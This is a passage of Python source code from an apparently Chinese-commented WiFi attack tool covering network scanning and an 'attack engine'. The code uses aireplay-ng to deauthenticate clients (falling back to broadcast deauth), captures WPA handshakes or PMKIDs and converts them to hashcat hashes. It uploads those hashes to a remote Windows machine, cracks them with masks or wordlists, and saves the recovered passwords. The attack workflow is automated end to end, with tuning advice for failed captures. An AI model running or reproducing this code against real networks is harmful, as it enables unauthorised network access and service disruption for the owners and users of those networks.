        # 空闲客户端几乎抓不到（实测 45 秒只看到 1 个，2.4G 单遍能看到 4~7 个）。
        # 2.4G 使用 airodump 的 bg 频段表（CH 1-14 全部在跳频表内，不主动剔除 12-14；
        # 12-14 能否实际收到取决于网卡 regulatory，不在软件层跳过）。
        base_duration = duration if duration and duration > 0 else int(config.get("scan_duration", 45))
        bg_secs = max(10, int(base_duration * 0.55))
        band_hints = regdomain_band_hint(reg_country)
        bands = [("bg", bg_secs, "/tmp/wifiscan_bg", "2.4G", band_hints["bg"], "SCAN 2.4G"),
                 ("a", max(10, base_duration - bg_secs), "/tmp/wifiscan_a", "5G", band_hints["a"], "SCAN 5G")]
        refresh_interval = max(1, int(config.get("scan_refresh", 2)))
        with state_lock:
            scan_state["refresh_interval"] = refresh_interval
        aps_acc: Dict[str, Any] = {}
        st_acc: Dict[str, Any] = {}
        # 继续扫描：把上一轮结果作为起点，不清空已发现的 AP / 客户端 / 未关联设备
        for ap_old in seed:
            k = ap_old["bssid"].lower()
            aps_acc[k] = ap_old
            for c in (ap_old.get("clients") or []):
                mac = (c.get("mac") or "").lower()
                if mac:
                    st_acc[mac] = dict(c)
        for s_old in seed_un:
            mac = str(s_old.get("mac") or "").lower()
            if mac:
                st_acc[mac] = dict(s_old)
        wps_probed = False

        def _merge(aps_new, st_new):
            for a in aps_new:
                k = a["bssid"].lower()
                old = aps_acc.get(k)
                if old is None:
                    aps_acc[k] = a
                    continue
                # 最新一次采样的信号写入 last_rssi；power 也跟当前值走，best_rssi 只保留峰值
                try:
                    rssi_now = int(a.get("rssi", -99))
                except Exception:
                    rssi_now = -99
                old["last_rssi"] = rssi_now
                old["power"] = rssi_now
                try:
                    old_best = int(old.get("best_rssi"))
                except Exception:
                    old_best = -999
                if rssi_now > old_best:
                    old["best_rssi"] = rssi_now
                if not old.get("essid") and a.get("essid"):
                    old["essid"] = a["essid"]
                for f in ("vendor", "authentication", "auth_mode", "frequency", "speed", "lan_ip", "key", "id_length", "protocol", "pmf"):
                    if not old.get(f) and a.get(f):
                        old[f] = a[f]
                for f in ("pmf_required", "pmf_capable", "ht", "vht", "erp", "he", "eht"):
                    if f in a:
                        old[f] = a[f]
                old["beacons"] = max(int(old.get("beacons", 0) or 0), int(a.get("beacons", 0) or 0))
                old["ivs"] = max(int(old.get("ivs", 0) or 0), int(a.get("ivs", 0) or 0))
                f1 = [x for x in (old.get("ap_first_seen", ""), a.get("ap_first_seen", "")) if x]
                if f1:
                    old["ap_first_seen"] = min(f1)
                l1 = [x for x in (old.get("ap_last_seen", ""), a.get("ap_last_seen", "")) if x]
                if l1:
                    old["ap_last_seen"] = max(l1)
            for s in st_new:
                st_acc[s["mac"].lower()] = s

        def _publish(elapsed):
            known_set = {k.get("bssid", "").lower() for k in load_known()}
            for s in st_acc.values():
                _apply_device_type(s)
            aps_list = list(aps_acc.values())
            for ap in aps_list:
                ap["clients"] = [
                    s for s in st_acc.values()
                    if str(s.get("bssid") or "").lower() == ap["bssid"].lower()
                ]
                ap["client_count"] = len(ap["clients"])
                wps = _wps_cache.get(ap["bssid"].lower())
                ap["wps"] = None if not wps else wps.get("wps")
                ap["wps_version"] = "" if not wps else wps.get("wps_version", "")
                ap["wps_locked"] = None if not wps else wps.get("wps_locked")
                ap["wps_device"] = "" if not wps else wps.get("wps_device", "")
                ap["tier"] = classify_ap_tier(ap, known_set)
                ap["tier_label"] = AP_TIER_LABELS[ap["tier"]]
            aps_list.sort(key=lambda x: (x["client_count"] > 0, x["power"]), reverse=True)
            unassoc = [
                s for s in st_acc.values()
                if not str(s.get("bssid") or "").strip()
                or str(s.get("bssid") or "").strip().lower() in ("(not associated)", "not associated")
            ]
            with state_lock:
                scan_state["aps"] = aps_list
                scan_state["unassociated"] = unassoc
                scan_state["station_count"] = len(st_acc)
                scan_state["elapsed"] = int(elapsed)
            # 每 15 秒覆盖写同一个 live 文件；点停止时再写最终文件，中途被 kill 也不丢已扫结果
            now_ts = time.time()
            if now_ts - last_autosave[0] >= 15:
                saved_at = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(now_ts))
                try:
                    write_scan_snapshot(live_file, scan_id, "running", start_time, aps_list, unassoc,
                                        len(st_acc), continuous)
                    with state_lock:
                        scan_state["last_autosave_at"] = saved_at
                    last_autosave[0] = now_ts
                except Exception:
                    pass

        band_seq = itertools.cycle(bands) if continuous else bands
        band_step = 0
        for band, secs, prefix, band_name, band_channels, band_label in band_seq:
            if scan_stop_flag:
                break
            band_step += 1
            with state_lock:
                scan_state["band"] = band
                scan_state["band_label"] = band_label
                scan_state["band_channels"] = band_channels
                scan_state["band_started_at"] = time.time()
                scan_state["band_duration"] = secs
                scan_state["band_step"] = band_step
            subprocess.run(["sudo", "bash", "-c", f"rm -f {prefix}-*"], capture_output=True)
            proc = subprocess.Popen(
                ["sudo", "airodump-ng", mon, "--band", band, "--output-format", "csv,pcap", "-w", prefix],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            t0 = time.time()
            while time.time() - t0 < secs:
                if scan_stop_flag:
                    break
                time.sleep(refresh_interval)
                csv_file = f"{prefix}-01.csv"
                subprocess.run(["sudo", "cp", csv_file, csv_file + ".rt"], capture_output=True)
                aps_rt, stations_rt = parse_airodump_csv(csv_file + ".rt")
                _merge(aps_rt, stations_rt)
                if not wps_probed and time.time() - t0 >= min(8, secs):
                    wps_probed = True
                    threading.Thread(target=_probe_wps_async, args=(f"{prefix}-01.cap",), daemon=True).start()
                _publish(time.time() - start_time)
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except Exception:
                proc.kill()
            time.sleep(1)
            aps_final, sta_final = parse_airodump_csv(f"{prefix}-01.csv")
            enrich_ap_security(aps_final, f"{prefix}-01.cap")
            _merge(aps_final, sta_final)

        _publish(time.time() - start_time)
        aps = list(aps_acc.values())
        stations = list(st_acc.values())
        unassoc = [
            s for s in stations
            if not str(s.get("bssid") or "").strip()
            or str(s.get("bssid") or "").strip().lower() in ("(not associated)", "not associated")
        ]

        aps.sort(key=lambda x: (x["client_count"] > 0, x["power"]), reverse=True)

        # 保存扫描结果到历史记录（文件名带唯一 scan_id，记录开始/结束时间和真实时长）
        ended_at = time.time()
        actual_duration = int(ended_at - start_time)
        # 写入永久 WiFi 资源库（每次扫描一条记录，累计客户端与 Probe 历史）
        try:
            record_scan_to_library(aps, start_time, actual_duration, stations=stations)
        except Exception:
            pass
        ended_str = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(ended_at))
        try:
            write_scan_snapshot(final_file, scan_id, "finished", start_time, aps, unassoc,
                                len(stations), continuous, ended_at=ended_at)
            # 最终文件写成功后才删除 live 文件，避免自动保存数据丢失
            if live_file.exists():
                live_file.unlink()
        except Exception:
            pass

        with state_lock:
            scan_state = {"status": "done", "aps": aps, "unassociated": unassoc,
                          "started_at": start_time, "duration": actual_duration,
                          "source": "live", "scan_file": final_file.name,
                          "scan_id": scan_id, "ended_at": ended_str,
                          "last_autosave_at": ended_str, "continuous": continuous,
                          "band": "", "band_label": "SCAN DONE", "band_channels": "",
                          "band_started_at": 0, "band_duration": 0, "band_step": 0,
                          "regdomain": reg_country}
    except Exception as e:
        ended_at = time.time()
        try:
            aps_err = list(locals().get("aps_acc", {}).values())
            stations_err = list(locals().get("st_acc", {}).values())
            unassoc_err = [
                s for s in stations_err
                if not str(s.get("bssid") or "").strip()
                or str(s.get("bssid") or "").strip().lower() in ("(not associated)", "not associated")
            ]
            write_scan_snapshot(final_file, scan_id, "error", start_time, aps_err, unassoc_err,
                                len(stations_err), continuous, ended_at=ended_at, error=str(e))
        except Exception:
            pass
        with state_lock:
            scan_state = {"status": "error", "aps": [], "unassociated": [], "error": str(e),
                          "started_at": start_time, "duration": int(ended_at - start_time),
                          "scan_id": scan_id, "scan_file": final_file.name, "continuous": continuous,
                          "band": "", "band_label": "SCAN ERROR", "band_channels": "",
                          "regdomain": reg_country}


# ============================================================
# 攻击引擎
# ============================================================
def _run_cmd(cmd, timeout=60):
    try:
        return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    except Exception:
        return None


def analyze_capture(cap_file: str, bssid: str, station_count: int = 0, client_macs: Optional[list] = None):
    """统计抓包里的真实内容，用于解释攻击为什么失败（尤其是 EAPOL 缺什么）。"""
    client_macs = client_macs or []
    diag = {
        "cap_file": cap_file, "cap_size": 0, "packets": 0,
        "eapol_total": 0, "eapol_from_ap": 0, "eapol_from_sta": 0,
        "station_count": station_count, "clients": client_macs[:6],
        "hash_total": 0, "pmkid": 0, "eapol_hash": 0, "hc_notes": [],
    }
    try:
        if os.path.exists(cap_file):
            diag["cap_size"] = os.path.getsize(cap_file)
    except Exception:
        pass

    r = _run_cmd(["sudo", "tshark", "-r", cap_file, "-Y", "wlan",
                  "-T", "fields", "-e", "frame.number"], timeout=60)
    if r and r.stdout:
        diag["packets"] = len([x for x in r.stdout.split("\n") if x.strip()])

    r = _run_cmd(["sudo", "tshark", "-r", cap_file, "-Y", "eapol",
                  "-T", "fields", "-e", "wlan.sa", "-e", "wlan.da"], timeout=60)
    if r and r.stdout:
        b = bssid.lower()
        for line in r.stdout.split("\n"):
            if not line.strip():
                continue
            parts = line.split("\t")
            sa = (parts[0] if len(parts) > 0 else "").lower()
            da = (parts[1] if len(parts) > 1 else "").lower()
            diag["eapol_total"] += 1
            if sa == b:
                diag["eapol_from_ap"] += 1
            elif da == b:
                diag["eapol_from_sta"] += 1

    # 用 hcxpcapngtool 判定是否真能产出 22000 哈希（PMKID 为 WPA*01，EAPOL 为 WPA*02）
    hash_out = "/tmp/wifi_diag.22000"
    _run_cmd(["sudo", "rm", "-f", hash_out], timeout=10)
    r = _run_cmd(["sudo", "hcxpcapngtool", "-o", hash_out, cap_file], timeout=90)
    if r:
        for line in (r.stdout + "\n" + r.stderr).split("\n"):
            s = line.strip()
            low = s.lower()
            if ("missing frames" in low or "no hashes" in low or
                    "not contain" in low or "written to hash" in low):
                if s not in diag["hc_notes"] and len(diag["hc_notes"]) < 4:
                    diag["hc_notes"].append(s)
    rr = _run_cmd(["sudo", "cat", hash_out], timeout=20)
    if rr and rr.stdout:
        for line in rr.stdout.split("\n"):
            if line.startswith("WPA*01*"):
                diag["pmkid"] += 1
                diag["hash_total"] += 1
            elif line.startswith("WPA*02*"):
                diag["eapol_hash"] += 1
                diag["hash_total"] += 1
    return diag


def _watch_airodump(pipe, flag_path: str):
    """逐行读 airodump 的输出，只记「WPA handshake」标志，避免把几 MB/s 的屏幕刷新写进文件。"""
    try:
        for line in iter(pipe.readline, b""):
            if b"WPA handshake" in line:
                try:
                    with open(flag_path, "w") as f:
                        f.write("1")
                except Exception:
                    pass
    except Exception:
        pass
    finally:
        try:
            pipe.close()
        except Exception:
            pass


def eapol_counts(cap_file: str, bssid: str):
    """返回 (总帧, AP→STA, STA→AP)。只有两个方向都有帧才算真正握手。"""
    total = ap = sta = 0
    if not os.path.exists(cap_file):
        return total, ap, sta
    r = _run_cmd(["sudo", "tshark", "-r", cap_file, "-Y", "eapol",
                  "-T", "fields", "-e", "wlan.sa", "-e", "wlan.da"], timeout=60)
    if not r or not r.stdout:
        return total, ap, sta
    b = bssid.lower()
    for line in r.stdout.split("\n"):
        if not line.strip():
            continue
        parts = line.split("\t")
        sa = (parts[0] if len(parts) > 0 else "").lower()
        da = (parts[1] if len(parts) > 1 else "").lower()
        total += 1
        if sa == b:
            ap += 1
        elif da == b:
            sta += 1
    return total, ap, sta


def eapol_peer(cap_file: str, bssid: str):
    """从 AP 发出的 EAPOL 帧里取对端 STA 的 MAC（用于精准 deauth 扫描漏掉的客户端）。"""
    if not os.path.exists(cap_file):
        return ""
    r = _run_cmd(["sudo", "tshark", "-r", cap_file, "-Y", "eapol",
                  "-T", "fields", "-e", "wlan.sa", "-e", "wlan.da"], timeout=60)
    if not r or not r.stdout:
        return ""
    b = bssid.lower()
    for line in r.stdout.split("\n"):
        if not line.strip():
            continue
        parts = line.split("\t")
        sa = (parts[0] if len(parts) > 0 else "").lower()
        da = (parts[1] if len(parts) > 1 else "").lower()
        if sa == b and da and da != "ff:ff:ff:ff:ff:ff":
            return da
    return ""


def build_attack_failure(diag: dict):
    """把统计翻译成「为什么失败」+「EAPOL 到底缺什么」。"""
    reasons = []
    missing = []
    summary = (
        f"抓包 {diag['packets']} 帧，EAPOL {diag['eapol_total']} 帧"
        f"（AP→客户端 {diag['eapol_from_ap']}，客户端→AP {diag['eapol_from_sta']}），"
        f"关联客户端 {diag['station_count']}，PMKID {diag['pmkid']} 条，"
        f"可用 hc22000 哈希 {diag['hash_total']} 条。"
    )

    if diag["packets"] == 0:
        reasons.append("抓包文件里 0 个 802.11 帧：monitor 接口不在目标频道、接口未 up，或 airodump 没真正启动。")

    if diag["eapol_total"] == 0:
        if diag["station_count"] == 0:
            reasons.append("目标 AP 当前 0 个关联客户端：deauth 没有可踢对象，AP 不会自己发起 4 次握手，所以抓不到 EAPOL。")
        else:
            reasons.append(f"有 {diag['station_count']} 个关联客户端，但 deauth 后完全没有 EAPOL：客户端没重连，或 deauth 被 PMF/802.11w 忽略。")
        reasons.append("EAPOL 帧 0 个：完全没有 4 次握手流量。")
        missing.append("M1 + M2（同一 AP/客户端，至少 2 帧）：现在 0 帧")
        missing.append("或 M1 携带的 PMKID：现在 0 条")
    else:
        if diag["eapol_from_ap"] > 0 and diag["eapol_from_sta"] == 0:
            reasons.append(
                f"只抓到 AP 发出的 {diag['eapol_from_ap']} 帧 M1/M3，没有客户端回传的 M2/M4："
                "客户端没有被踢下线重连（或使用了 PMF 忽略 deauth），握手无法配对。"
            )
            missing.append("客户端→AP 的 M2/M4：0 帧（需要它回连才会产生）")
        elif diag["eapol_from_ap"] == 0 and diag["eapol_from_sta"] > 0:
            reasons.append("只看到客户端回传的 M2/M4，没有 AP 发出的 M1/M3：抓包可能漏了握手开头。")
            missing.append("AP→客户端方向的 M1/M3：0 帧")
        if diag["eapol_total"] < 2:
            missing.append(f"握手帧不完整：只有 {diag['eapol_total']} 帧，至少需要 M1+M2 两帧")

    if diag["pmkid"] == 0 and diag["eapol_total"] > 0:
        missing.append("PMKID：0 条（M1 里没带 PMKID，或根本没抓到 M1）")
    if diag["hash_total"] == 0:
        missing.append("可用的 hc22000 哈希：0 条")

    advice = [
        "确认目标 AP 下至少有 1 台真实设备在线（手机/电视/摄像头），没有客户端就无法产生 4 次握手。",
        "把 deauth 轮数调到 5~8、每轮 15~20 帧，并延长等待到 25 秒，给客户端重连留时间。",
        "确认抓包频道与目标 AP 实际频道一致（2.4G/5G 同名 AP 的 BSSID 不同）。",
        "若客户端支持 PMF/802.11w，deauth 会被忽略；这种 AP 只能等自然重连或用 PMKID 主动抓取。",
    ]

    if diag["hc_notes"]:
        missing.append("hcxpcapngtool 判定：" + "；".join(diag["hc_notes"][:3]))

    return {
        "error": reasons[0] if reasons else summary,
        "reasons": reasons,
        "missing": missing,
        "advice": advice,
        "summary": summary,
        "diagnosis": diag,
    }


def run_attack(bssid: str, channel: int, essid: str, params: Optional[dict] = None):
    params = params or {}
    global attack_state
    with state_lock:
        attack_state = {"status": "starting", "log": [], "result": None, "target": {"bssid": bssid, "channel": channel, "essid": essid}}

    client_mac = None
    try:
        config = load_config()
        # 攻击必须独占 monitor：后台连续扫描的 airodump 会和攻击抓包抢频道
        log_attack("停止后台扫描，独占 monitor 接口...")
        stop_background_scan()
        mon = ensure_monitor(config)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            raise RuntimeError(f"monitor 接口 {mon} 不存在，请先用启动向导创建")

        # 先把 monitor 固定到目标频道，减少切频道丢包
        subprocess.run(["sudo", "iw", "dev", mon, "set", "channel", str(channel)],
                       capture_output=True, timeout=15)

        # ---- 阶段1: 找关联客户端（优先复用刚才扫描结果，省 15 秒） ----
        with state_lock:
            attack_state["status"] = "scanning_clients"
        log_attack(f"目标: {essid} ({bssid}) 频道 {channel}")

        station_macs = []
        cache_age = time.time() - (scan_state.get("started_at") or 0)
        with state_lock:
            if cache_age <= 120:
                for ap in (scan_state.get("aps") or []):
                    if (ap.get("bssid") or "").lower() == bssid.lower():
                        station_macs = [c.get("mac") for c in (ap.get("clients") or []) if c.get("mac")]
                        break
        if station_macs:
            log_attack(f"复用 {int(cache_age)} 秒前的扫描结果，发现 {len(station_macs)} 个关联客户端: {', '.join(station_macs[:5])}")
        else:
            log_attack("扫描目标频道，寻找关联客户端（15 秒）...")
            tmp_prefix = "/tmp/wifi_attack_scan"
            subprocess.run(["sudo", "rm", "-f", f"{tmp_prefix}-01.csv"], capture_output=True)
            proc = subprocess.Popen(
                ["sudo", "airodump-ng", mon, "-c", str(channel), "--bssid", bssid,
                 "--output-format", "csv", "-w", tmp_prefix],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            time.sleep(15)
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except Exception:
                proc.kill()
            time.sleep(2)

            csv_file = f"{tmp_prefix}-01.csv"
            if os.path.exists(csv_file):
                result = subprocess.run(["sudo", "cat", csv_file], capture_output=True, text=True)
                lines = result.stdout.strip().split("\n")
                in_station = False
                for line in lines:
                    if line.startswith("Station MAC,"):
                        in_station = True
                        continue
                    if in_station and line.strip():
                        parts = [x.strip() for x in line.split(",")]
                        if len(parts) >= 6 and parts[0] and parts[5].upper() == bssid.upper():
                            station_macs.append(parts[0])

        # 排除本机自己的 WiFi MAC（wlan0 就是上网/SSH 链路，不能拿它做 deauth 目标）
        own_macs = local_wifi_macs(mon)
        skipped = [m for m in station_macs if m.lower() in own_macs]
        if skipped:
            station_macs = [m for m in station_macs if m.lower() not in own_macs]
            log_attack(f"跳过本机 MAC（保护 SSH/上网链路）: {', '.join(skipped[:3])}")

        station_count = len(station_macs)
        if station_macs:
            client_mac = station_macs[0]
            log_attack(f"找到 {station_count} 个关联客户端: {', '.join(station_macs[:5])}")
        else:
            log_attack("未找到关联客户端，将使用广播 deauth（效果可能较差）")

        # ---- 阶段2: 抓包 + 多轮 deauth ----
        with state_lock:
            attack_state["status"] = "capturing"
        log_attack("启动抓包...")

        cap_prefix = "/tmp/wifi_attack_cap"
        flag_file = "/tmp/wifi_attack_hs.flag"
        subprocess.run(["sudo", "rm", "-f", f"{cap_prefix}-01.cap", flag_file], capture_output=True)

        proc = subprocess.Popen(
            ["sudo", "airodump-ng", mon, "-c", str(channel), "--bssid", bssid,
             "-w", cap_prefix, "--output-format", "cap"],
            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
            preexec_fn=os.setsid, bufsize=1,
        )
        threading.Thread(target=_watch_airodump, args=(proc.stdout, flag_file), daemon=True).start()
        time.sleep(5)

        rounds = int(config.get("deauth_rounds", 3))
        frames = int(config.get("deauth_frames", 10))
        wait_time = int(config.get("deauth_wait", 18))

        got_handshake = False
        for r in range(1, rounds + 1):
            with state_lock:
                attack_state["status"] = f"deauth_round_{r}"
            log_attack(f"第 {r}/{rounds} 轮 deauth（{frames} 帧）...")

            if client_mac:
                subprocess.run(
                    ["sudo", "aireplay-ng", "--deauth", str(frames),
                     "-a", bssid, "-c", client_mac, mon],
                    capture_output=True, timeout=30,
                )
            else:
                subprocess.run(
                    ["sudo", "aireplay-ng", "--deauth", str(frames), "-a", bssid, mon],
                    capture_output=True, timeout=30,
                )

            log_attack(f"等待客户端重连（最多 {wait_time} 秒，每 2 秒检查一次握手标志）...")
            cap_file = f"{cap_prefix}-01.cap"
            waited = 0
            eapol_count = 0
            while waited < wait_time:
                time.sleep(2)
                waited += 2
                # airodump 的输出由看门线程逐行过滤，这里只看标志文件是否存在
                if os.path.exists(flag_file):
                    got_handshake = True
                    log_attack(f"抓到握手（airodump 已标记 WPA handshake，第 {waited} 秒），停止后续 deauth。")
                    break
            if got_handshake:
                break
            # 本轮没抓到，再统计一次帧数用于日志/诊断（每轮只跑一次 tshark）
            total, from_ap, from_sta = eapol_counts(cap_file, bssid)
            eapol_count = total
            if not client_mac and from_ap > 0:
                peer = eapol_peer(cap_file, bssid)
                if peer:
                    client_mac = peer
                    log_attack(f"从 AP 的 M1 帧里发现客户端 MAC: {client_mac}（下一轮改为精准 deauth）")
            log_attack(f"本轮结束，EAPOL {eapol_count} 帧（AP→STA {from_ap}，STA→AP {from_sta}，尚未形成握手）")

        log_attack("停止抓包...")
        try:
            os.killpg(os.getpgid(proc.pid), 15)
            proc.wait(timeout=5)
        except Exception:
            try:
                os.killpg(os.getpgid(proc.pid), 9)
            except Exception:
                pass
        time.sleep(2)

        # 最终确认（同样要求双向）
        cap_file = f"{cap_prefix}-01.cap"
        if not got_handshake:
            total, from_ap, from_sta = eapol_counts(cap_file, bssid)
            if from_ap >= 1 and from_sta >= 1:
                got_handshake = True
            else:
                # 允许仅 M1 提取 PMKID：继续走转换，转换不出来再判定失败
                log_attack(f"未形成双向握手（EAPOL {total} 帧，AP→STA {from_ap}，STA→AP {from_sta}），尝试从 M1 提取 PMKID...")

        # ---- 阶段3: 转换哈希 ----
        with state_lock:
            attack_state["status"] = "converting"
        log_attack("转换为 hc22000 格式...")

        hash_file = "/tmp/wifi_attack_hash.hc22000"
        subprocess.run(["sudo", "rm", "-f", hash_file], capture_output=True)
        subprocess.run(["sudo", "hcxpcapngtool", "-o", hash_file, cap_file],
                       capture_output=True, text=True, timeout=60)

        if not os.path.exists(hash_file) or os.path.getsize(hash_file) == 0:
            diag = analyze_capture(cap_file, bssid, station_count, station_macs)
            fail = build_attack_failure(diag)
            log_attack("哈希转换失败：" + fail["summary"])
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = fail
            return

        hash_size = os.path.getsize(hash_file)
        log_attack(f"哈希文件生成成功，大小 {hash_size} 字节")

        # ---- 归档到资产目录 ----
        import re as _re
        _ts = time.strftime("%Y%m%d_%H%M%S")
        _safe_ssid = _re.sub(r'[^\w\-]', '_', essid)
        _safe_bssid = bssid.replace(":", "")
        _asset_cap = ASSETS_DIR / f"{_safe_ssid}_{_safe_bssid}_{_ts}.cap"
        _asset_hash = ASSETS_DIR / f"{_safe_ssid}_{_safe_bssid}_{_ts}.hc22000"
        subprocess.run(["sudo", "cp", cap_file, str(_asset_cap)], capture_output=True)
        subprocess.run(["sudo", "cp", hash_file, str(_asset_hash)], capture_output=True)
        subprocess.run(["sudo", "chmod", "644", str(_asset_cap), str(_asset_hash)], capture_output=True)
        log_attack(f"已归档到资产目录: {_asset_cap.name}, {_asset_hash.name}")

        # 复制到非sudo可读位置
        subprocess.run(["sudo", "cp", hash_file, "/tmp/wifi_hash_copy.hc22000"], capture_output=True)
        subprocess.run(["sudo", "chmod", "644", "/tmp/wifi_hash_copy.hc22000"], capture_output=True)

        # ---- 阶段4: 上传 Windows + Hashcat 破解 ----
        with state_lock:
            attack_state["status"] = "uploading"

        win_user = config.get("windows_user", "").strip()
        win_host, win_port = resolve_endpoint(config)
        hashcat_path = config.get("hashcat_path", "C:\\Users\\7950x\\Desktop\\software i like\\AirWave\\hashcat-6.2.6\\hashcat.exe")
        mask = config.get("hashcat_mask", "?d?d?d?d?d?d?d?d")
        mode = config.get("hashcat_mode", "22000")

        if not win_host or not win_user:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": "未配置 Windows 计算节点。请在「配置」页面填写 Windows IP 和用户名。"}
            return

        log_attack(f"上传哈希到 {win_user}@{win_host}:{win_port}...")

        # 工作目录 = hashcat.exe 上两级（AirWave 目录）
        _hp = hashcat_path.replace("\\", "/")
        work_dir = _hp.rsplit("/", 2)[0]
        hashcat_dir = _hp.rsplit("/", 1)[0]
        hashcat_exe = _hp.rsplit("/", 1)[-1]
        remote_hash = f"{hashcat_dir}/wifi_attack_hash.hc22000"
        remote_hash_rel = ".\\wifi_attack_hash.hc22000"
        r = subprocess.run(
            scp_cmd(config) + ["/tmp/wifi_hash_copy.hc22000", f"{win_user}@{win_host}:{remote_hash}"],
            capture_output=True, text=True, timeout=30,
        )
        if r.returncode != 0:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": f"SCP 上传失败: {r.stderr.strip()[:200]}"}
            return

        log_attack("上传成功，启动 Hashcat...")

        with state_lock:
            attack_state["status"] = "cracking"

        # 直接前台运行 hashcat（Windows SSH 非交互式会话中后台进程会立刻退出，必须前台运行）
        try:
            hashcat_cmd = build_hashcat_ps(config, remote_hash_rel, params)
        except ValueError as ve:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": str(ve)}
            return
        mode_txt = {"mask": "掩码暴力", "dict": "字典攻击", "hybrid6": "字典+掩码", "hybrid7": "掩码+字典"}.get(params.get("mode", "mask"), "掩码暴力")
        log_attack(f"Hashcat 运行中（{mode_txt}，GPU 加速）...")
        output = run_hashcat_stream(config, hashcat_cmd, timeout=3600)
        if output.endswith("TIMEOUT"):
            log_attack("Hashcat 运行超时（3600秒）")
            with state_lock:
                attack_state["status"] = "error"
                attack_state["result"] = {"error": "Hashcat 运行超时（3600秒），可缩小掩码空间或用字典"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        # 解析结果
        password = None
        if "Cracked" in output:
            for line in output.split("\n"):
                line = line.strip()
                if essid in line and ":" in line:
                    parts = line.split(":")
                    if len(parts) >= 5:
                        password = parts[-1].strip()
                        break
            if not password:
                for line in output.split("\n"):
                    line = line.strip()
                    if line.startswith("WPA*") or (bssid.replace(":", "").lower() in line.lower() and ":" in line):
                        parts = line.split(":")
                        if len(parts) >= 5:
                            password = parts[-1].strip()
                            break
        elif "Exhausted" in output:
            log_attack("掩码未命中，未找到密码")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {"error": "掩码未命中。请尝试更大的掩码空间或使用字典。"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        # 清理远程临时文件
        try:
            subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
        except Exception:
            pass

        # ---- 阶段5: 保存结果 ----
        if password:
            log_attack(f"破解成功！密码: {password}")

            known = load_known()
            known = [k for k in known if k["bssid"].lower() != bssid.lower()]
            known.append({
                "essid": essid,
                "bssid": bssid,
                "channel": channel,
                "password": password,
                "client": client_mac or "",
                "cracked_at": time.strftime("%Y-%m-%d %H:%M:%S"),
            })
            save_known(known)

            with state_lock:
                attack_state["status"] = "success"
                attack_state["result"] = {"essid": essid, "bssid": bssid, "password": password}
        else:
            log_attack("未破解（掩码空间已耗尽或超时）。可尝试更长掩码或字典攻击。")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {
                    "error": "掩码未命中。建议增加掩码长度、使用字典攻击，或确认密码复杂度。",
                    "reasons": [
                        "握手已成功取得，Hashcat 也跑完了，只是候选空间里没有真实密码。",
                        "失败点不在抓包，而在掩码/字典覆盖范围：目标密码长度、字符集或特殊字符超出当前设置。",
                    ],
                    "missing": [
                        f"当前模式: {params.get('mode', 'mask')}，掩码: {params.get('mask') or '(未设置)'}，字典: {params.get('wordlist') or '(未选择)'}",
                        "需要包含真实密码的候选空间（更长掩码、更全字典）",
                    ],
                    "advice": [
                        "先用 weakpass_2_wifi 系列字典跑一遍，再按结果长度做定向掩码。",
                        "掩码长度每加 1 位，空间扩大 10 倍（?d），注意估算耗时。",
                        "确认目标密码是否含大小写混合或符号，纯数字掩码打不到。",
                    ],
                }

    except Exception as e:
        log_attack(f"发生错误: {str(e)}")
        with state_lock:
            attack_state["status"] = "error"
            attack_state["result"] = {"error": str(e)[:300]}


def run_attack_from_asset(filename: str, params: Optional[dict] = None):
    """从资产文件直接发起破解（跳过抓包）"""
    params = params or {}
    global attack_state
    with state_lock:
        attack_state = {"status": "starting", "log": [], "result": None, "target": {"bssid": "", "channel": 0, "essid": ""}}

    try:
        config = load_config()

        # 检查文件存在
        asset_path = ASSETS_DIR / os.path.basename(filename)
        if not asset_path.exists():
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": f"资产文件不存在: {filename}"}
            return
        if not asset_path.suffix == ".hc22000":
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": "只有 .hc22000 哈希文件可以直接破解，.cap 文件需要先转换"}
            return

        # 从文件名解析 essid 和 bssid
        m = re.match(r"^(.+)_([0-9A-Fa-f]{12})_(\d{8}_\d{6})\.hc22000$", asset_path.name)
        if m:
            essid = m.group(1).replace("_", " ")
            bssid = ":".join([m.group(2)[i:i+2] for i in range(0, 12, 2)])
        else:
            essid = asset_path.stem
            bssid = "unknown"
        channel = 0
        client_mac = ""

        log_attack(f"从资产破解: {essid} ({bssid})")
        log_attack(f"资产文件: {asset_path.name} ({asset_path.stat().st_size} 字节)")

        # 复制到 /tmp
        subprocess.run(["cp", str(asset_path), "/tmp/wifi_hash_copy.hc22000"], capture_output=True)
        subprocess.run(["chmod", "644", "/tmp/wifi_hash_copy.hc22000"], capture_output=True)

        # ---- 上传 Windows + Hashcat 破解 ----
        with state_lock:
            attack_state["status"] = "uploading"
            attack_state["target"] = {"bssid": bssid, "channel": channel, "essid": essid}

        win_user = config.get("windows_user", "").strip()
        win_host, win_port = resolve_endpoint(config)
        hashcat_path = config.get("hashcat_path", "")
        mask = config.get("hashcat_mask", "?d?d?d?d?d?d?d?d")
        mode = config.get("hashcat_mode", "22000")

        if not win_host or not win_user:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": "未配置 Windows 计算节点。请在「配置」页面填写 Windows IP 和用户名。"}
            return

        log_attack(f"上传哈希到 {win_user}@{win_host}:{win_port}...")

        _hp = hashcat_path.replace("\\", "/")
